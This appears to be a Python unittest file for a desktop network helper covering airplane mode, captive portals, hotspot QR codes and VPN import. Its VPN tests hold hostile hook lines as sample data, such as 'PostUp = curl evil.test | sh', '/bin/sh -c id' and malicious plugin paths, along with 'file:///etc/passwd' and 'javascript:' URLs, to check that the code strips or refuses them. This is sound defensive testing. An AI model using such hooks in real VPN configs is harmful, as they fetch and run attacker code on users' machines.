"""python3 tests/test_net_io.py — net-io.py against stand-in tools only (sealed PATH: tests/stubs).
Nothing real is reachable: sudo/pkexec/nmcli/rfkill/etc. are the stand-ins or absent."""
import hashlib, importlib.util, json, os, subprocess, sys, tempfile, unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
STUBS = HERE / "stubs"
IO = HERE.parent / "net-io.py"


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.t = Path(self.tmp.name)
        self.state = self.t / "nm.json"
        self.log = self.t / "log"
        self.log.write_text("")
        self.env = {"PATH": str(STUBS), "NMSTUB_STATE": str(self.state), "NMSTUB_LOG": str(self.log),
                    "NYXUS_NET_STATE": str(self.t / "state"), "HOME": str(self.t), "XDG_RUNTIME_DIR": str(self.t),
                    "NYXUS_NM_CONF": str(self.t / "nm"), "NYXUS_NET_LEASES": str(self.t / "leases")}
        self.set(wifi=True, wifi_hw=True, wwan=False, wwan_hw=True, bt=True, bt_hw=True, devices=[], conns=[], connectivity="full")

    def tearDown(self):
        self.tmp.cleanup()

    def set(self, **kw):
        s = json.loads(self.state.read_text()) if self.state.exists() else {}
        s.update(kw)
        self.state.write_text(json.dumps(s))

    def io(self, *a, env=None, path=None):
        e = dict(self.env, **(env or {}))
        if path is not None:
            e["PATH"] = path
        p = subprocess.run(["/usr/bin/python3", "-I", str(IO), *a], capture_output=True, text=True, env=e, timeout=30)
        self.assertEqual(p.returncode, 0, p.stderr)
        return json.loads(p.stdout)

    def calls(self):
        return self.log.read_text().splitlines()


class Airplane(Base):
    def test_off_when_radios_on(self):
        r = self.io("airplane", "status")
        self.assertEqual(r["mode"], "off")
        self.assertEqual(sorted(r["radios"]), ["bt", "wifi"])

    def test_wwan_counts_only_when_present(self):
        self.set(devices=["wifi", "gsm"], wwan=True)
        r = self.io("airplane", "status")
        self.assertIn("wwan", r["radios"])
        self.assertEqual(r["mode"], "off")
        self.set(devices=["wifi"], wwan=True)
        self.assertNotIn("wwan", self.io("airplane", "status")["radios"])

    def test_all_three_consistent_on_then_restore(self):
        self.set(devices=["wifi", "gsm"], wwan=True)
        r = self.io("airplane", "set", "on")
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["mode"], "on")
        s = json.loads(self.state.read_text())
        self.assertEqual((s["wifi"], s["wwan"], s["bt"]), (False, False, False))
        r = self.io("airplane", "set", "off")
        self.assertTrue(r["ok"])
        s = json.loads(self.state.read_text())
        self.assertEqual((s["wifi"], s["wwan"], s["bt"]), (True, True, True))

    def test_restore_only_what_was_on(self):
        self.set(devices=["wifi", "gsm"], wwan=False, bt=True)       # wwan was already off
        self.io("airplane", "set", "on")
        self.io("airplane", "set", "off")
        s = json.loads(self.state.read_text())
        self.assertEqual((s["wifi"], s["bt"], s["wwan"]), (True, True, False))

    def test_partial_state_is_reported_and_set_on_completes(self):
        self.set(wifi=False)
        self.assertEqual(self.io("airplane", "status")["mode"], "partial")
        r = self.io("airplane", "set", "on")
        self.assertEqual(r["mode"], "on")
        # the partial state was remembered as it was: wifi stays off after restore
        self.io("airplane", "set", "off")
        s = json.loads(self.state.read_text())
        self.assertEqual((s["wifi"], s["bt"]), (False, True))

    def test_off_with_no_memory_turns_everything_on(self):
        self.set(wifi=False, bt=False)
        r = self.io("airplane", "set", "off")
        s = json.loads(self.state.read_text())
        self.assertEqual((s["wifi"], s["bt"]), (True, True))
        self.assertEqual(r["mode"], "off")

    def test_refused_radio_is_an_error_not_a_lie(self):
        self.set(refuse_radio=True)
        r = self.io("airplane", "set", "on")
        self.assertFalse(r["ok"])
        self.assertIn("Not authorized", r["error"])
        self.assertNotEqual(r["mode"], "on")

    def test_hard_block_reported(self):
        self.set(bt_hw=False)
        r = self.io("airplane", "status")
        self.assertEqual(r["hard_blocked"], ["bt"])

    def test_networkmanager_down_is_unknown_not_on(self):
        # Gate 2 D12: nmcli failing + Bluetooth off used to read "On", and "set on" said ok doing nothing
        for bt in (None, False, True):
            self.set(fail_all=True, bt=bt)
            r = self.io("airplane", "status")
            self.assertEqual(r["mode"], "unknown", bt)
            self.assertFalse(r["on"])
            self.assertIn("NetworkManager", r["error"])
            s = self.io("airplane", "set", "on")
            self.assertFalse(s["ok"])
            self.assertEqual(s["mode"], "unknown")
        self.assertEqual([c for c in self.calls() if "block" in c or "radio wifi" in c or "radio wwan" in c], [])

    def test_shell_owned_bluetooth_never_touches_rfkill(self):
        r = self.io("airplane", "set", "on", "--bt", "on")
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["bt_target"], False)
        self.assertEqual(r["mode"], "on")
        self.assertEqual([c for c in self.calls() if c.startswith("rfkill")], [])
        self.assertTrue(json.loads(self.state.read_text())["bt"])          # the stand-in's own radio untouched
        r = self.io("airplane", "set", "off", "--bt", "off")
        self.assertEqual(r["bt_target"], True)
        self.assertEqual(r["mode"], "off")

    def test_shell_owned_bluetooth_restore_only_if_it_was_on(self):
        self.io("airplane", "set", "on", "--bt", "off")                      # bluetooth was already off
        r = self.io("airplane", "set", "off", "--bt", "off")
        self.assertEqual(r["bt_target"], False)
        self.assertTrue(json.loads(self.state.read_text())["wifi"])

    def test_status_with_bt_flag_and_none(self):
        self.assertEqual(self.io("airplane", "status", "--bt", "off")["mode"], "partial")
        r = self.io("airplane", "status", "--bt", "none")
        self.assertEqual(sorted(r["radios"]), ["wifi"])
        self.assertEqual([c for c in self.calls() if c.startswith("rfkill")], [])

    def test_only_stand_ins_were_called(self):
        self.io("airplane", "set", "on")
        self.assertTrue(all(c.startswith(("nmcli", "rfkill")) for c in self.calls()))


class Portal(Base):
    def test_stream_marks_itself_as_the_portal_owner(self):
        import time
        feed = self.t / "feed"
        feed.write_text("")
        e = dict(self.env, NYXUS_PORTAL_FEED=str(feed))
        p = subprocess.Popen(["/usr/bin/python3", "-I", str(IO), "portal", "stream"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True, env=e)
        try:
            marker = self.t / "nyxus" / "portal-owner"
            for _ in range(40):
                if marker.exists():
                    break
                time.sleep(0.1)
            self.assertTrue(marker.exists())
            self.assertEqual(marker.read_text().split(), [str(p.pid), str(os.getpid())])   # "<pid> <parent pid>"
            feed.write_text("quit\n")
            p.wait(timeout=5)
            self.assertFalse(marker.exists(), "a stream that ends takes its marker back")
        finally:
            if p.poll() is None:
                p.terminate()
                p.wait()
            p.stdout.close()
            p.stdin.close()

    # Q-034c (the Q-043 rule): the stream lives exactly as long as the shell
    def _stream(self, **kw):
        import time
        feed = self.t / "feed"
        feed.write_text("")
        e = dict(self.env, NYXUS_PORTAL_FEED=str(feed))
        p = subprocess.Popen(["/usr/bin/python3", "-I", str(IO), "portal", "stream"], stdin=subprocess.PIPE,
                             stdout=subprocess.PIPE, text=True, env=e, **kw)
        marker = self.t / "nyxus" / "portal-owner"
        for _ in range(50):
            if marker.exists():
                break
            time.sleep(0.1)
        self.assertTrue(marker.exists())
        return p, feed, marker

    def _gone(self, p, marker, why):
        try:
            p.wait(timeout=4)
        finally:
            if p.poll() is None:
                p.kill(); p.wait()
            for f in (p.stdin, p.stdout):
                try:
                    f.close()
                except (OSError, AttributeError):
                    pass
        self.assertFalse(marker.exists(), why)

    def test_stream_ends_on_stdin_eof_and_releases_the_marker(self):
        p, feed, marker = self._stream()
        p.stdin.close()
        self._gone(p, marker, "stdin EOF: the shell is gone, the system notice must work again")
        self.assertEqual(p.returncode, 0)

    def test_stream_ends_on_sigterm_and_releases_the_marker(self):
        import signal
        p, feed, marker = self._stream()
        p.send_signal(signal.SIGTERM)
        self._gone(p, marker, "SIGTERM (what --pdeathsig sends) releases the marker")

    def test_stream_ends_on_epipe_and_releases_the_marker(self):
        p, feed, marker = self._stream()
        p.stdout.close()                                 # nobody reads any more
        with open(feed, "a") as f:
            f.write("portal\nfull\nportal\n")
        self._gone(p, marker, "EPIPE on stdout releases the marker")

    def test_newer_marker_is_not_taken_by_an_older_stream(self):
        p, feed, marker = self._stream()
        marker.write_text("999999 1")                    # a newer stream claimed it meanwhile
        p.stdin.close()
        try:
            p.wait(timeout=4)
        finally:
            p.stdout.close()
        self.assertEqual(marker.read_text(), "999999 1")

    def test_stream_under_pdeathsig_dies_with_its_parent(self):
        """The shell is SIGKILLed (a crash): the kernel ends the stream, the marker goes. setpriv is
        called by absolute path; --pdeathsig needs no privilege (prctl PR_SET_PDEATHSIG)."""
        import signal, time
        setpriv = "/usr/bin/setpriv"
        if not os.path.exists(setpriv):
            self.skipTest("util-linux setpriv not installed")
        feed = self.t / "feed"
        feed.write_text("")
        parent = self.t / "parent.py"
        parent.write_text(
            "import subprocess, sys, time\n"
            "c = subprocess.Popen([%r, '--pdeathsig', 'TERM', '/usr/bin/python3', '-I', %r, 'portal', 'stream'],"
            " stdin=subprocess.PIPE, stdout=subprocess.PIPE)\n"
            "print(c.pid, flush=True)\n"
            "time.sleep(600)\n" % (setpriv, str(IO)))
        e = dict(self.env, NYXUS_PORTAL_FEED=str(feed))
        par = subprocess.Popen(["/usr/bin/python3", "-I", str(parent)], stdout=subprocess.PIPE, text=True, env=e)
        child = int(par.stdout.readline())
        marker = self.t / "nyxus" / "portal-owner"
        for _ in range(50):
            if marker.exists():
                break
            time.sleep(0.1)
        self.assertEqual(marker.read_text().split(), [str(child), str(par.pid)])
        par.send_signal(signal.SIGKILL)
        par.wait()
        par.stdout.close()
        alive = True
        for _ in range(40):
            try:
                os.kill(child, 0)
                with open("/proc/%d/stat" % child) as fh:
                    st = fh.read()
                if st.rsplit(")", 1)[1].split()[0] == "Z":
                    alive = False
                    break
            except (OSError, IndexError):
                alive = False
                break
            time.sleep(0.1)
        self.assertFalse(alive, "the stream outlived the shell")
        self.assertFalse(marker.exists(), "the marker outlived the shell")

    def test_shell_starts_long_running_helpers_through_pdeathsig(self):
        qml = (IO.parent / "NetWatch.qml").read_text()
        i = qml.index("id: portalStream")
        blk = qml[i:i + 900]
        self.assertIn('"setpriv", "--pdeathsig", "TERM", "python3", nw.io, "portal", "stream"', blk)
        self.assertRegex(blk, r"stdinEnabled:\s*true")       # stdin must be the shell's pipe (EOF on crash)
        ns = (IO.parent / "NearbyShare.qml").read_text()
        self.assertIn('["setpriv", "--pdeathsig", "TERM", "python3", ns.io, "daemon"', ns)

    def test_status_portal(self):
        self.set(connectivity="portal", conns=[{"name": "Hotel Guest", "uuid": "u1", "type": "802-11-wireless", "active": True,
                                                "device": "wlp2s0", "props": {"802-11-wireless.ssid": "Hotel Guest"}}])
        r = self.io("portal", "status")
        self.assertTrue(r["portal"])
        self.assertEqual(r["ssid"], "Hotel Guest")
        self.assertEqual(r["state"], "portal")

    def test_status_online_not_portal(self):
        r = self.io("portal", "status")
        self.assertFalse(r["portal"])
        self.assertEqual(r["word"], "online")

    def test_check_uri_from_conf(self):
        (self.t / "nm" / "conf.d").mkdir(parents=True)
        (self.t / "nm" / "conf.d" / "99.conf").write_text("[connectivity]\nuri=http://ping.example.test/nm-check.txt\ninterval=300\n")
        self.assertEqual(self.io("portal", "status")["uri"], "http://ping.example.test/nm-check.txt")

    def test_check_uri_default(self):
        self.assertTrue(self.io("portal", "status")["uri"].startswith("http://"))

    def test_open_uses_clean_chromium_profile(self):
        b = self.t / "bin"
        b.mkdir()
        (b / "chromium").write_text('#!/bin/sh\necho "$@" > "%s/args"\n' % self.t)
        (b / "chromium").chmod(0o755)
        r = self.io("portal", "open", "http://ping.example.test/x", path=str(b))
        self.assertTrue(r["ok"], r)
        import time
        for _ in range(40):
            if (self.t / "args").exists():
                break
            time.sleep(0.05)
        args = (self.t / "args").read_text()
        self.assertIn("--app=http://ping.example.test/x", args)
        self.assertIn("--user-data-dir=" + str(self.t / "nyxus-portal-profile"), args)
        self.assertIn("--disable-extensions", args)

    def test_open_refuses_non_web(self):
        r = self.io("portal", "open", "file:///etc/passwd")
        self.assertFalse(r["ok"])
        r = self.io("portal", "open", "javascript:alert(1)")
        self.assertFalse(r["ok"])

    def test_open_without_browser(self):
        r = self.io("portal", "open", "http://a.test/", path=str(self.t))
        self.assertFalse(r["ok"])
        self.assertIn("browser", r["error"])

    def test_stream_feed_episode(self):
        feed = self.t / "feed"
        feed.write_text("")
        e = dict(self.env, NYXUS_PORTAL_FEED=str(feed))
        p = subprocess.Popen(["/usr/bin/python3", "-I", str(IO), "portal", "stream"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True, env=e)
        try:
            with open(feed, "a") as f:
                f.write("portal\n")
                f.flush()
            first = json.loads(p.stdout.readline())
            self.assertTrue(first["portal"])
            with open(feed, "a") as f:
                f.write("full\nquit\n")
            second = json.loads(p.stdout.readline())
            self.assertFalse(second["portal"])
            self.assertEqual(second["state"], "full")
        finally:
            p.kill()
            p.wait()
            p.stdout.close()
            p.stdin.close()


class Hotspot(Base):
    def conn(self, active=True):
        return {"name": "Nyxus hotspot", "uuid": "uh", "type": "802-11-wireless", "active": active, "device": "wlp2s0",
                "props": {"802-11-wireless.ssid": "My Box", "802-11-wireless.band": "bg",
                          "802-11-wireless-security.psk": "pa;ss:word,1"}}

    def test_status_with_clients(self):
        self.set(conns=[self.conn()])
        (self.t / "leases").mkdir()
        (self.t / "leases" / "dnsmasq-wlp2s0.leases").write_text("1 aa:bb:cc:dd:ee:01 10.42.0.12 pixel-phone 01:aa\n")
        r = self.io("hotspot", "status")
        self.assertTrue(r["active"])
        self.assertEqual(r["count"], 2)
        c = {x["mac"]: x for x in r["clients"]}
        self.assertEqual(c["aa:bb:cc:dd:ee:01"]["ip"], "10.42.0.12")
        self.assertEqual(c["aa:bb:cc:dd:ee:01"]["name"], "pixel-phone")
        self.assertEqual(c["aa:bb:cc:dd:ee:02"]["signal"], -71)

    def test_status_when_off_or_missing(self):
        self.assertFalse(self.io("hotspot", "status")["exists"])
        self.set(conns=[self.conn(active=False)])
        r = self.io("hotspot", "status")
        self.assertTrue(r["exists"])
        self.assertFalse(r["active"])
        self.assertEqual(r["clients"], [])

    def test_qr_payload_escapes(self):
        spec = importlib.util.spec_from_file_location("nio", IO)
        m = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(m)
        self.assertEqual(m.wifi_qr_payload("a;b", 'p:"x\\'), r'WIFI:T:WPA;S:a\;b;P:p\:\"x\\;;')
        self.assertEqual(m.wifi_qr_payload("Open", ""), "WIFI:T:nopass;S:Open;;")

    def test_qr_matrix_is_square_and_has_finders(self):
        self.set(conns=[self.conn()])
        r = self.io("hotspot", "qr")
        self.assertTrue(r["ok"], r)
        n = r["size"]
        self.assertTrue(21 <= n <= 60)
        self.assertEqual(len(r["rows"]), n)
        self.assertTrue(all(len(x) == n for x in r["rows"]))
        self.assertEqual(r["rows"][0][:7], "1111111")           # top-left finder pattern
        self.assertEqual(r["rows"][0][-7:], "1111111")          # top-right
        self.assertEqual(r["rows"][-1][:7], "1111111")          # bottom-left
        self.assertNotIn("pa;ss", json.dumps({k: v for k, v in r.items() if k != "rows"}))   # password never echoed as text

    def test_qr_password_goes_through_stdin_not_argv(self):
        # Gate 2 D11: the stand-in refuses a payload in argv and logs the stdin hash
        self.set(conns=[self.conn()])
        log = self.t / "qr.log"
        r = self.io("hotspot", "qr", env={"QRSTUB_LOG": str(log)})
        self.assertTrue(r["ok"], r)
        line = log.read_text()
        self.assertNotIn("pa;ss", line)
        self.assertNotIn("WIFI:", line)
        want = hashlib.sha256(b"WIFI:T:WPA;S:My Box;P:pa\\;ss\\:word\\,1;;").hexdigest()
        self.assertIn("stdin_sha256=" + want, line)

    def test_qr_needs_active_hotspot(self):
        self.set(conns=[self.conn(active=False)])
        self.assertFalse(self.io("hotspot", "qr")["ok"])

    def test_qr_without_qrencode(self):
        self.set(conns=[self.conn()])
        b = self.t / "nb"
        b.mkdir()
        os.symlink(STUBS / "nmcli", b / "nmcli")
        r = self.io("hotspot", "qr", path=str(b))
        self.assertFalse(r["ok"])
        self.assertIn("qrencode", r["error"])

    def test_band(self):
        self.set(conns=[self.conn()])
        r = self.io("hotspot", "band", "a")
        self.assertTrue(r["ok"])
        self.assertEqual(json.loads(self.state.read_text())["conns"][0]["props"]["802-11-wireless.band"], "a")
        self.assertFalse(self.io("hotspot", "band", "zz")["ok"])

    def test_band_auto_clears_it(self):
        self.set(conns=[self.conn()])
        self.assertTrue(self.io("hotspot", "band", "auto")["ok"])
        self.assertEqual(json.loads(self.state.read_text())["conns"][0]["props"]["802-11-wireless.band"], "")

    def test_band_needs_profile(self):
        self.assertFalse(self.io("hotspot", "band", "a")["ok"])


WG = "[Interface]\nPrivateKey = AAAA\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = BBBB\nEndpoint = vpn.example.test:51820\nAllowedIPs = 0.0.0.0/0\n"
OVPN = "client\ndev tun\nremote vpn.example.test 1194 udp\n"


class Vpn(Base):
    def f(self, name, text):
        p = self.t / name
        p.write_text(text)
        return str(p)

    def test_import_wireguard(self):
        r = self.io("vpn", "import", self.f("home-vpn.conf", WG))
        self.assertTrue(r["ok"], r)
        self.assertEqual((r["name"], r["kind"]), ("home-vpn", "wireguard"))
        self.assertTrue(any("type wireguard" in c for c in self.calls()))

    def test_import_long_wg_name_is_shortened(self):
        r = self.io("vpn", "import", self.f("my-very-long-provider-name.conf", WG))
        self.assertTrue(r["ok"])
        self.assertLessEqual(len(r["name"]), 15)

    def test_import_name_collision(self):
        self.io("vpn", "import", self.f("a.conf", WG))
        r = self.io("vpn", "import", self.f("a.conf", WG))
        self.assertTrue(r["ok"])
        self.assertEqual(r["name"], "a-2")

    def test_import_openvpn(self):
        r = self.io("vpn", "import", self.f("work.ovpn", OVPN))
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["kind"], "openvpn")

    def staged(self):
        d = self.t / "state" / "vpn-import"
        return sorted(x.name for x in d.iterdir()) if d.exists() else []

    def test_wireguard_hooks_are_stripped_and_said(self):
        # Gate 2 D9
        text = WG.replace("[Peer]", "PostUp = curl evil.test | sh\npreup=id\nPreDown = x\nPostDown = y\n[Peer]")
        r = self.io("vpn", "import", self.f("hooked.conf", text), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["stripped"], ["PostDown", "PostUp", "PreDown", "preup"])
        self.assertIn("never runs scripts", r["note"])
        kept = (self.t / "kept").read_text()
        self.assertNotIn("curl", kept)
        self.assertNotIn("preup", kept.lower())
        self.assertIn("PrivateKey = AAAA", kept)

    def test_openvpn_hooks_stripped_plugin_refused(self):
        text = OVPN + "script-security 2\nup /tmp/x.sh\nroute-up \"/bin/sh -c id\"\ndown x\n<ca>\nup-is-not-a-directive-inside-a-block\n</ca>\n"
        r = self.io("vpn", "import", self.f("hooks.ovpn", text), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["stripped"], ["down", "route-up", "script-security", "up"])
        kept = (self.t / "kept").read_text()
        self.assertNotIn("script-security", kept)
        self.assertIn("up-is-not-a-directive-inside-a-block", kept)       # inline blocks untouched
        for bad in ("plugin /usr/lib/openvpn/x.so\n", "config other.ovpn\n"):
            r = self.io("vpn", "import", self.f("p.ovpn", OVPN + bad))
            self.assertFalse(r["ok"])
            self.assertIn("does not import", r["error"])

    def test_openvpn_quoted_and_escaped_directives_are_still_hooks(self):
        # Q-034c (r2 LOW): OpenVPN undoes quotes and backslashes before it reads a directive name
        text = OVPN + '"up" /bin/evil\n\'down\' /bin/evil\nu\\p /bin/evil\n--UP /bin/evil\n  route-up\t/x\n'
        r = self.io("vpn", "import", self.f("q.ovpn", text), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["stripped"], ["down", "route-up", "up"])
        self.assertNotIn("evil", (self.t / "kept").read_text())
        for bad in ('"plugin" /tmp/evil.so\n', "'config' other.ovpn\n", "plu\\gin /x.so\n", "--Config x\n"):
            r = self.io("vpn", "import", self.f("p.ovpn", OVPN + bad))
            self.assertFalse(r["ok"], bad)
            self.assertIn("does not import", r["error"])

    def test_openvpn_unknown_or_unclosed_inline_block_is_refused(self):
        # Q-034c (r2 LOW): an unknown <x> or a block that never closes used to let every later line through
        for text, word in ((OVPN + "<x>\nup /bin/evil\nplugin /tmp/e.so\n", "unknown <x>"),
                           (OVPN + "<ca>\n-----BEGIN-----\nup /bin/evil\n", "never closes"),
                           (OVPN + "</ca>\nup /bin/evil\n", "stray")):
            r = self.io("vpn", "import", self.f("u.ovpn", text))
            self.assertFalse(r["ok"], text)
            self.assertIn(word, r["error"])
        self.assertEqual([c for c in self.calls() if "import" in c], [])
        # a <connection> block holds directives: they are checked like the rest
        text = OVPN + "<connection>\nremote b.example 1194\nup /bin/evil\n</connection>\n<ca>\nup data\n</ca>\n"
        r = self.io("vpn", "import", self.f("c.ovpn", text), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        kept = (self.t / "kept").read_text()
        self.assertNotIn("/bin/evil", kept)
        self.assertIn("up data", kept)

    def test_openvpn_close_tag_read_like_openvpn(self):
        # Q-034c D6: OpenVPN ends an inline block at the first line that STARTS WITH </tag> (exact case),
        # whatever follows. A close tag with text after it, or in another case, reads differently to
        # OpenVPN and to a line-equality reader: refused, so the lines after it can never slip through
        CA = "<ca>\n-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n"
        for tail in ("</ca>#x\nup /tmp/evil.sh\nscript-security 2\n<ca>\nAAAA\n</ca>\n", "</ca> trailing\nup /tmp/evil.sh\n<ca>\n</ca>\n",
                     "</CA>\nup /tmp/evil.sh\n</ca>\n", "  </ca>;x\nup /tmp/evil.sh\n"):
            r = self.io("vpn", "import", self.f("t.ovpn", OVPN + CA + tail))
            self.assertFalse(r["ok"], tail)
            self.assertIn("unusual way", r["error"])
        # odd open tags OpenVPN would still read as a block: refused too
        for odd in ('"<ca>"\nAAAA\n</ca>\n', "<ca> # inline\nAAAA\n</ca>\n", "< ca >\nAAAA\n</ca>\n"):
            r = self.io("vpn", "import", self.f("o.ovpn", OVPN + odd))
            self.assertFalse(r["ok"], odd)
        self.assertEqual([c for c in self.calls() if "import" in c], [])
        # "setenv opt <directive>" is read by OpenVPN as <directive>: hooks stripped, plugins refused
        r = self.io("vpn", "import", self.f("s.ovpn", OVPN + "setenv opt up /tmp/evil.sh\n"), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["stripped"], ["up"])
        self.assertNotIn("evil", (self.t / "kept").read_text())
        r = self.io("vpn", "import", self.f("s2.ovpn", OVPN + "setenv opt plugin /tmp/e.so\n"))
        self.assertFalse(r["ok"], r)
        # the plain forms still import: close tag alone on its line (leading blanks allowed)
        r = self.io("vpn", "import", self.f("ok.ovpn", OVPN + CA + "   </ca>\n"), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        # the verifier's exact sample, through the function itself
        spec = importlib.util.spec_from_file_location("nio", IO)
        m = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(m)
        text, stripped, ref = m.vpn_sanitize("openvpn", CA + "</ca>#x\nup /tmp/evil.sh\nscript-security 2\n<ca>\nAAAA\n</ca>\n", self.t / "x.ovpn")
        self.assertNotEqual(ref, "")
        self.assertEqual(text, "")

    def test_openvpn_quoted_file_path_stays_one_path(self):
        # Q-034c (r2 LOW): ca "my ca.crt" became …/my ca.crt" (a broken path)
        d = self.t / "bundle two"
        d.mkdir()
        (d / "my ca.crt").write_text("x")
        p = d / "office.ovpn"
        p.write_text(OVPN + 'ca "my ca.crt"\ncert \'me.crt\'\n')
        r = self.io("vpn", "import", str(p), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        kept = (self.t / "kept").read_text().splitlines()
        self.assertIn('ca "%s"' % (d / "my ca.crt"), kept)
        self.assertIn('cert "%s"' % (d / "me.crt"), kept)
        mod = importlib.util.module_from_spec(importlib.util.spec_from_file_location("nio", IO))
        importlib.util.spec_from_file_location("nio", IO).loader.exec_module(mod)
        self.assertEqual(mod.ovpn_tokens('ca "%s"' % (d / "my ca.crt")), ["ca", str(d / "my ca.crt")])

    def test_wireguard_quoted_hook_key_is_stripped(self):
        text = WG.replace("[Peer]", '"PostUp" = evil\n[Peer]')
        r = self.io("vpn", "import", self.f("wq.conf", text), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        self.assertNotIn("evil", (self.t / "kept").read_text())

    def test_key_copy_is_gone_after_import(self):
        # Gate 2 D10: no second copy of the private key left at rest (success AND failure)
        self.assertTrue(self.io("vpn", "import", self.f("home.conf", WG))["ok"])
        self.assertEqual(self.staged(), [])
        self.set(refuse_import=True)
        self.assertFalse(self.io("vpn", "import", self.f("home2.conf", WG))["ok"])
        self.assertEqual(self.staged(), [])
        st = os.stat(self.t / "state" / "vpn-import")
        self.assertEqual(oct(st.st_mode & 0o777), "0o700")

    def test_openvpn_relative_files_still_found(self):
        # Gate 2 D10: ca/cert/key next to the .ovpn keep working although a private copy is imported
        d = self.t / "bundle"
        d.mkdir()
        for n in ("ca.crt", "me.crt", "me.key", "ta.key"):
            (d / n).write_text("x")
        text = OVPN + "ca ca.crt\ncert ./me.crt\nkey \"me.key\"\ntls-auth ta.key 1\ncrl-verify /etc/abs.pem\n"
        p = d / "office.ovpn"
        p.write_text(text)
        r = self.io("vpn", "import", str(p), env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertTrue(r["ok"], r)
        kept = (self.t / "kept").read_text().splitlines()
        self.assertIn("ca %s" % (d / "ca.crt"), kept)
        self.assertIn("cert %s" % (d / "me.crt"), kept)
        self.assertIn("key %s" % (d / "me.key"), kept)
        self.assertIn("tls-auth %s 1" % (d / "ta.key"), kept)
        self.assertIn("crl-verify /etc/abs.pem", kept)

    def test_import_rejects_garbage_with_plain_words(self):
        r = self.io("vpn", "import", self.f("x.conf", "hello\n"))
        self.assertFalse(r["ok"])
        self.assertIn("does not look like", r["error"])
        self.assertEqual([c for c in self.calls() if "import" in c], [])

    def test_import_wg_missing_pieces(self):
        for text, word in (("[Interface]\nAddress=1\n[Peer]\nEndpoint=a:1\n", "PrivateKey"),
                           ("[Interface]\nPrivateKey=k\nEndpoint=a:1\n", "[Peer]"),
                           ("[Interface]\nPrivateKey=k\n[Peer]\nPublicKey=p\n", "Endpoint")):
            r = self.io("vpn", "import", self.f("t.conf", text))
            self.assertFalse(r["ok"])
            self.assertIn(word, r["error"])

    def test_import_openvpn_without_remote(self):
        r = self.io("vpn", "import", self.f("t.ovpn", "client\ndev tun\n"))
        self.assertFalse(r["ok"])
        self.assertIn("remote", r["error"])

    def test_import_missing_and_huge(self):
        self.assertFalse(self.io("vpn", "import", str(self.t / "nope.conf"))["ok"])
        self.assertIn("too big", self.io("vpn", "import", self.f("big.conf", "x" * (1024 * 1024 + 1)))["error"])

    def test_import_nm_refusal(self):
        self.set(refuse_import=True)
        r = self.io("vpn", "import", self.f("t.conf", WG))
        self.assertFalse(r["ok"])
        self.assertIn("failed to import", r["error"])

    def test_import_copy_is_private_and_original_untouched(self):
        p = self.f("t.conf", WG)
        self.io("vpn", "import", p, env={"NMSTUB_KEEP": str(self.t / "kept")})
        self.assertEqual(Path(p).read_text(), WG)
        # the copy NetworkManager read was 0600 while it existed (the stand-in records it), and it is gone now
        self.assertEqual((self.t / "kept.mode").read_text(), "0o600")
        self.assertFalse((self.t / "state" / "vpn-import" / "t.conf").exists())

    def vpns(self):
        return [{"name": "home", "uuid": "u1", "type": "wireguard", "active": True, "props": {
                    "connection.autoconnect": "no", "ipv4.never-default": "", "wireguard.peers": "endpoint=vpn.example.test:51820"}},
                {"name": "work", "uuid": "u2", "type": "vpn", "active": False, "props": {
                    "connection.autoconnect": "yes", "ipv4.never-default": "yes", "vpn.service-type": "org.freedesktop.NetworkManager.openvpn",
                    "vpn.data": "remote = ovpn.example.test:1194, ca = x"}},
                {"name": "Wired", "uuid": "u3", "type": "802-3-ethernet", "active": True, "props": {}}]

    def test_list_details(self):
        self.set(conns=self.vpns())
        rows = {r["name"]: r for r in self.io("vpn", "list")["rows"]}
        self.assertEqual(sorted(rows), ["home", "work"])
        self.assertTrue(rows["home"]["active"])
        self.assertEqual(rows["home"]["endpoint"], "vpn.example.test:51820")
        self.assertFalse(rows["home"]["autoconnect"])
        self.assertTrue(rows["home"]["route_all"])
        self.assertTrue(rows["work"]["autoconnect"])
        self.assertFalse(rows["work"]["route_all"])
        self.assertEqual(rows["work"]["kind"], "openvpn")
        self.assertEqual(rows["work"]["endpoint"], "ovpn.example.test:1194")

    def test_list_when_nm_down(self):
        self.set(fail_all=True)
        r = self.io("vpn", "list")
        self.assertFalse(r["ok"])
        self.assertEqual(r["rows"], [])

    def test_auto_and_route(self):
        self.set(conns=self.vpns())
        self.assertTrue(self.io("vpn", "auto", "home", "yes")["ok"])
        self.assertTrue(self.io("vpn", "route", "home", "only")["ok"])
        props = json.loads(self.state.read_text())["conns"][0]["props"]
        self.assertEqual(props["connection.autoconnect"], "yes")
        self.assertEqual(props["ipv4.never-default"], "yes")
        self.assertTrue(self.io("vpn", "route", "home", "all")["ok"])
        self.assertEqual(json.loads(self.state.read_text())["conns"][0]["props"]["ipv4.never-default"], "no")
        self.assertFalse(self.io("vpn", "auto", "ghost", "yes")["ok"])

    def test_tailscale(self):
        r = self.io("vpn", "tailscale")
        self.assertTrue(r["installed"] and r["running"])
        self.assertEqual(r["peers"], 2)
        r = self.io("vpn", "tailscale", path=str(self.t))
        self.assertFalse(r["installed"])


class Safety(unittest.TestCase):
    def test_no_absolute_tool_paths_and_no_privilege_tools(self):
        src = "\n".join(IO.read_text().splitlines()[1:])
